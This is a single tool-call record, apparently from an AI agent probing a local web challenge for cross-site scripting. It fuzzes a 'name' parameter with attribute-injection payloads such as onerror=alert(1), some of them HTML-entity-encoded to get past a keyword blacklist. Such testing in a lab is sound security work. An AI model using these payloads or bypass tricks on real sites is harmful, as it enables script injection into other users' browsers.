# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"验证 HTML 实体编码绕过黑名单的可行性，并检查 alert/onerror/script 关键字是否被单独过滤","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"keyword":"Sorry you can't use","max-body-size":1200,"max-requests":8,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:33076/page","variables":{"p":["x\" onerror=alert\u0026#40;\u0026apos;XSS\u0026apos;\u0026#41; x=\"","x\" onerror=confirm\u0026#40;1\u0026#41; x=\"","x\" onerror=alert(1) x=\"","onerror","alert","script"]}},"identifier":"entity_bypass_probe"}
```

